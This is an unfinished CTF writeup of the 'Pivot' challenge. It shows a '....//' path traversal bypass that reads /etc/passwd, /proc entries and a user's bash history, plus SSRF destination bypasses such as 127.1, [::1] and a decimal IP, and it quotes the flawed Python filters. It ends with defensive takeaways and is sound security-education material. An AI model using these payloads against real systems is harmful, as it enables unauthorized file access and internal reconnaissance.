---
title: "Path bypass with ....// (partial) | BSides Algiers 2k26 Pivot writeup"
summary: "A partial record of a challenge I did not finish. I read files through a relative-path bypass in read, then found a weak destination check in fetch and an admin app listening inside, and stopped there."
comment: "Not finishing it stings. But if I leave what I had, it should be a clue the next time I see the same shape."
---

A writeup of "Pivot", a misc challenge from BSides Algiers 2k26 CTF. I did not solve it. This is a partial record, covering the file-read hole and the weak destination check that I confirmed.

> You said you can hack into any system, right?
> Prove it.

- Connection: Press "Start Instance" on the CTF page to get `ncat --ssl-verify <host> 443` (one server per team, expires after 30 minutes; each connection lasts up to 10 minutes)
- Files: none
- Tags: zip-slip, misc, path-traversal, ssrf

**I could not solve this challenge.** This records what I found. I did not reach the flag.

## First look

```
+-------------+
|  P I V O T  |
+-------------+

commands:
  read <path>    read a file from files/
  fetch <url>    fetch a url
  exit
```

## What I confirmed

### 1. `read` can read outside `files/` (path traversal)

```
> read ../../etc/passwd
[*] reading files/etc/passwd          ← "../" is removed
[-] not found
> read /etc/passwd
[-] absolute paths are not allowed
> read ....//....//etc/passwd
[*] reading files/../../etc/passwd    ← "../" remains after removal
```

It removes `../` only once. So if you write `....//`, the `../` in the middle is removed and a `../` is left behind. With 6 levels, I could read `/etc/passwd`.

```
> read ....//....//....//....//....//....//etc/passwd
root:x:0:0:root:/root:/bin/bash
...
sysadmin:x:1001:1001::/home/sysadmin:/bin/bash
app:x:1002:1002::/opt/app:/usr/sbin/nologin
```

### 2. The service source

`/proc/self/cmdline` showed `python3 /opt/app/app.py`, so I read that.

```python
def do_read(path):
    if path.startswith("/"):
        say("[-] absolute paths are not allowed")
        return
    path = unquote(path.replace("../", ""))      # removes it only once, then also URL-decodes
    ...
    data = f.read(LIMIT + 1)                     # up to 4096 bytes; binary is not shown

def do_fetch(url):
    ...
    host = urlsplit(url).hostname or ""
    if host in ("localhost", "127.0.0.1"):        # rejects only these 2 by string match
        say("[-] blocked: no localhost allowed")
        return
    p = subprocess.run(
        ["curl", "-sSi", "--max-time", "2", "--proto", "=http,gopher",
         "--max-filesize", "65536", "--url", url], ...)
```

### 3. The destination check in `fetch` is weak (SSRF)

- `http://localhost/` and `http://127.0.0.1/` are rejected.
- `http://127.1/`, `http://0.0.0.0/`, `http://[::1]/`, and `http://2130706433/` pass the check (port 80 was closed, so I got "connection refused").
- External name resolution does not work (`http://example.com/` gives "could not resolve host").
- Only http and gopher are allowed.

### 4. Another service runs inside the container

`/proc/net/tcp` showed a port listening on `127.0.0.1`.

```
0: 0100007F:227C ... 0A ...  1001     ← 0x227C = port 8828 on 127.0.0.1, user 1001 (sysadmin)
1: 00000000:0539 ... 0A ...  1002     ← port 1337 (this interactive service itself)
```

The process list (`/proc/<pid>/cmdline`):

```
python3 -m uvicorn admin:app --app-dir /opt/admin --host 127.0.0.1 --port 8828 --log-level critical
```

### 5. `sysadmin`'s command history

I could read `/home/sysadmin/.bash_history`. It showed the admin app being started (uvicorn launched with `ADMIN_TOKEN` in an environment variable, on a random port from 8000 to 8999) and `cat /opt/backup/restore.py`.

## Where I stopped

I stopped investigating here. I did not read the admin app source (`/opt/admin`) or `/opt/backup/restore.py`, and I never connected to the admin app.

The zip-slip from the tags (a hole where, when extracting a zip, the `../` in file names is not checked, so files are written outside the target folder) has not shown up yet. The `restore.py` from the history looks related, but I have not checked.

## Takeaways so far

- A fix that removes `../` only once can be bypassed with `....//`. If you remove it, repeat until none remain, or check that the normalized path is under the intended folder.
- If the destination check is a string match, you can bypass it with other ways of writing the same destination (`127.1`, `0.0.0.0`, `[::1]`, a decimal IP).
- If `/proc` is readable, you can learn running processes, listening ports, and even environment variables. Even a hole that only reads files gives a lot of information.
